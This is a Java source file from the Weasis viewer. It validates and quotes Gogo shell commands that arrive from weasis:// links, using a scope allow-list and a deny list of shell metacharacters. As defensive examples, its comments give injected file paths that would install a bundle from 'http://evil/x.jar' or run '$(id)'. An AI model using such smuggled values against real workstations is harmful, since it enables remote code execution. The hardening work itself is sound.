/*
 * Copyright (c) 2026 Weasis Team and other contributors.
 *
 * This program and the accompanying materials are made available under the terms of the Eclipse
 * Public License 2.0 which is available at https://www.eclipse.org/legal/epl-2.0, or the Apache
 * License, Version 2.0 which is available at https://www.apache.org/licenses/LICENSE-2.0.
 *
 * SPDX-License-Identifier: EPL-2.0 OR Apache-2.0
 */
package org.weasis.pref;

import java.util.HashSet;
import java.util.Locale;
import java.util.Optional;
import java.util.Set;
import java.util.regex.Pattern;

/**
 * Decides which commands a {@code weasis://} link or a configuration service may run. They come
 * from outside the workstation and are executed by the Gogo shell, whose language can install and
 * start bundles ({@code felix:start}, {@code $.context}), chain commands or redirect the output to
 * a file. A command is accepted only when it is a single call of a Weasis command: a scope of the
 * allowed list and arguments that are plain words or quoted strings.
 *
 * <p>The command line of the workstation and the local shell are not restricted.
 */
public final class LinkCommands {

  /**
   * The launcher property that adds scopes to the allowed list (comma separated), for the commands
   * of a site plugin. It can be set by a Java option, never by a link.
   */
  public static final String P_SCOPES = "weasis.link.command.scopes"; // NON-NLS

  /**
   * The Java option or site setting listing the file servers a link may open files from; read by
   * {@code org.weasis.core.api.net.FileServerPolicy}. A link cannot set it.
   */
  public static final String P_FILE_SERVERS = "weasis.trusted.file.servers"; // NON-NLS

  /** The option telling a command that it comes from a link, see {@link #markAsLink}. */
  public static final String LINK_OPTION = "--link"; // NON-NLS

  /** The commands that open a file or a URL, in lower case. They accept {@link #LINK_OPTION}. */
  private static final Set<String> FILE_COMMANDS =
      Set.of("dicom:get", "dicom:rs", "image:get", "acquire:patient", "redact:library"); // NON-NLS

  /** The scopes of the Weasis commands meant to be called from a link. */
  public static final Set<String> DEFAULT_SCOPES =
      Set.of("weasis", "dicom", "image", "dcmview2d", "redact", "acquire"); // NON-NLS

  private static final Pattern COMMAND_NAME = Pattern.compile("([A-Za-z][\\w.-]*):[A-Za-z][\\w-]*");

  /** Characters with a meaning for the Gogo parser outside a quoted string. */
  private static final String UNQUOTED_SPECIAL = ";|&{}()[]<>$`"; // NON-NLS

  private LinkCommands() {}

  /** The allowed scopes: the defaults plus those of the {@link #P_SCOPES} Java option. */
  public static Set<String> allowedScopes() {
    Set<String> scopes = new HashSet<>(DEFAULT_SCOPES);
    String extra = System.getProperty(P_SCOPES);
    if (extra != null) {
      for (String s : extra.split(",")) {
        String scope = s.strip().toLowerCase(Locale.ROOT);
        if (!scope.isEmpty()) {
          scopes.add(scope);
        }
      }
    }
    return scopes;
  }

  /**
   * Returns why the command must not run, or empty when it can run.
   *
   * @param command a command as the launcher passes it to the shell (without the leading '$')
   * @param scopes the allowed scopes, in lower case
   */
  public static Optional<String> refusal(String command, Set<String> scopes) {
    if (command == null || command.isBlank()) {
      return Optional.of("empty command"); // NON-NLS
    }
    // Checked on the text the shell receives: Gogo separates words only with a space or a tab
    for (int i = 0; i < command.length(); i++) {
      char c = command.charAt(i);
      if (Character.isISOControl(c) && c != '\t') {
        return Optional.of("control character"); // NON-NLS
      }
      if (Character.isWhitespace(c) && !isSeparator(c)) {
        return Optional.of("whitespace other than a space or a tab"); // NON-NLS
      }
    }
    int start = 0;
    while (start < command.length() && isSeparator(command.charAt(start))) {
      start++;
    }
    int end = start;
    while (end < command.length() && !isSeparator(command.charAt(end))) {
      end++;
    }
    var name = COMMAND_NAME.matcher(command.substring(start, end));
    if (!name.matches()) {
      return Optional.of("not a scoped command name"); // NON-NLS
    }
    String scope = name.group(1).toLowerCase(Locale.ROOT);
    if (!scopes.contains(scope)) {
      return Optional.of("the scope '" + scope + "' cannot be called from a link"); // NON-NLS
    }
    return checkArguments(command.substring(end));
  }

  /**
   * Adds {@link #LINK_OPTION} to a command that opens files, so that it checks the file servers it
   * is given. It is checked there, on the arguments the shell has decoded, and a running instance
   * receives the option with the command.
   */
  public static String markAsLink(String command) {
    String cmd = command.strip();
    int end = 0;
    while (end < cmd.length() && !isSeparator(cmd.charAt(end))) {
      end++;
    }
    String name = cmd.substring(0, end);
    String args = cmd.substring(end);
    if (!FILE_COMMANDS.contains(name.toLowerCase(Locale.ROOT))
        || args.startsWith(" " + LINK_OPTION + " ")) {
      return command;
    }
    return name + " " + LINK_OPTION + args;
  }

  /**
   * Wraps a value that comes from outside the workstation (a file path, a URI handed over by the OS
   * or a browser) as one single-quoted Gogo argument, safe to concatenate into a command string.
   * The Gogo parser expands no variable and runs no sub-command inside single quotes, so a path
   * such as {@code a";felix:start http://evil/x.jar;".dcm} or {@code study$(id).dcm} stays one
   * inert argument instead of breaking out of the command. An embedded single quote is closed,
   * escaped and reopened ({@code '\''}), the form {@link #checkArguments} accepts.
   *
   * <p>A value with a control character or with whitespace other than a space or a tab is rejected
   * (empty result): a legitimate path or URI has none, and such a value cannot be carried safely in
   * a single line handed to the shell.
   *
   * @param value the raw value, may be null
   * @return the quoted argument, or empty when the value cannot be represented as one
   */
  public static Optional<String> quoteArgument(String value) {
    if (value == null || value.isEmpty()) {
      return Optional.empty();
    }
    for (int i = 0; i < value.length(); i++) {
      char c = value.charAt(i);
      if (Character.isISOControl(c) || (Character.isWhitespace(c) && !isSeparator(c))) {
        return Optional.empty();
      }
    }
    return Optional.of("'" + value.replace("'", "'\\''") + "'");
  }

  /** The word separators of the Gogo parser. */
  private static boolean isSeparator(char c) {
    return c == ' ' || c == '\t';
  }

  /**
   * Arguments must be words or quoted strings: no command separator, pipe, closure, sub-command,
   * redirection, assignment or variable. A variable is not expanded in a single-quoted string, it
   * is in a double-quoted one.
   */
  private static Optional<String> checkArguments(String args) {
    char quote = 0;
    for (int i = 0; i < args.length(); i++) {
      char c = args.charAt(i);
      if (quote == '\'') {
        if (c == '\'') {
          quote = 0;
        }
      } else if (c == '\\') {
        i++; // The next character is escaped
      } else if (quote == '"') {
        if (c == '"') {
          quote = 0;
        } else if (c == '$') {
          return Optional.of("variable in a quoted string"); // NON-NLS
        }
      } else if (c == '\'' || c == '"') {
        quote = c;
      } else if (c == '=' && (i == 0 || isSeparator(args.charAt(i - 1)))) {
        // "cmd = other args" is an assignment that runs the other command
        return Optional.of("assignment"); // NON-NLS
      } else if (UNQUOTED_SPECIAL.indexOf(c) >= 0) {
        return Optional.of("the character '" + c + "' outside a quoted string"); // NON-NLS
      }
    }
    if (quote != 0) {
      return Optional.of("unterminated quoted string"); // NON-NLS
    }
    return Optional.empty();
  }
}
